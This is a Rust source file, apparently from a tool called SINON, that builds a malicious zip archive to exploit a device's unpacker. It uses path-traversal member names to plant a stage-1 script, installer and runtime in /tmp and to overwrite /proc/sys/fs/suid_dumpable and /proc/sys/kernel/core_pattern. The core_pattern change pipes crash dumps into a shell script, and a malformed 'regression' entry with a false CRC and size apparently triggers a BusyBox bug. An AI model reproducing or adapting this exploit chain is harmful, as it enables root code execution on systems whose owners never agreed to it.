// SPDX-License-Identifier: GPL-3.0-only
// Copyright © 2026 SINON contributors

use std::io;
use std::path::Path;

use crate::zip_archive::{self, Layout};
use crate::zip_records::Entry;

const STAGE1_MEMBER: &str = "../tmp/sinon-stage1.sh";
const INSTALLER_MEMBER: &str = "../tmp/sinon-installer";
const RUNTIME_MEMBER: &str = "../tmp/sinon-runtime";
const SUID_MEMBER: &str = "../proc/sys/fs/suid_dumpable";
const CORE_PATTERN_MEMBER: &str = "../proc/sys/kernel/core_pattern";
const CRASH_PRIMER_MEMBER: &str = "gen5wl-busybox-crash-primer";

const SUID_CONTENTS: &[u8] = b"2\n";
const CORE_PATTERN_CONTENTS: &[u8] = b"|/bin/sh /tmp/sinon-stage1.sh core-pattern\n";
const CRASH_PRIMER_CONTENTS: &[u8; 4096] = &[b'P'; 4096];

const REGRESSION_MEMBER: &str = "gen5wl-busybox-regression";
const REGRESSION_CRC32: u32 = 0x39;
const REGRESSION_UNCOMPRESSED_SIZE: u32 = 60;
const REGRESSION_PAYLOAD: &[u8; 55] = include_bytes!("../assets/busybox-regression.bin");

const ANCHOR_MEMBER: &str = "sinon-admission-anchor";
const ANCHOR_CONTENTS: &[u8] = b"SINON indexed admission anchor\n";

pub(crate) struct Artifacts<'a> {
    pub(crate) stage1: &'a [u8],
    pub(crate) installer: &'a [u8],
    pub(crate) runtime: &'a [u8],
}

pub(crate) fn apply(system_archive: &Path, artifacts: Artifacts<'_>) -> io::Result<Layout> {
    let entries = [
        Entry::stored(STAGE1_MEMBER, artifacts.stage1),
        Entry::stored(INSTALLER_MEMBER, artifacts.installer),
        Entry::stored(RUNTIME_MEMBER, artifacts.runtime),
        Entry::stored(SUID_MEMBER, SUID_CONTENTS),
        Entry::stored(CORE_PATTERN_MEMBER, CORE_PATTERN_CONTENTS),
        Entry::stored(CRASH_PRIMER_MEMBER, CRASH_PRIMER_CONTENTS),
        Entry::regression(
            REGRESSION_MEMBER,
            REGRESSION_PAYLOAD,
            REGRESSION_CRC32,
            REGRESSION_UNCOMPRESSED_SIZE,
        ),
        Entry::stored(ANCHOR_MEMBER, ANCHOR_CONTENTS),
    ];

    zip_archive::append(system_archive, &entries)
}
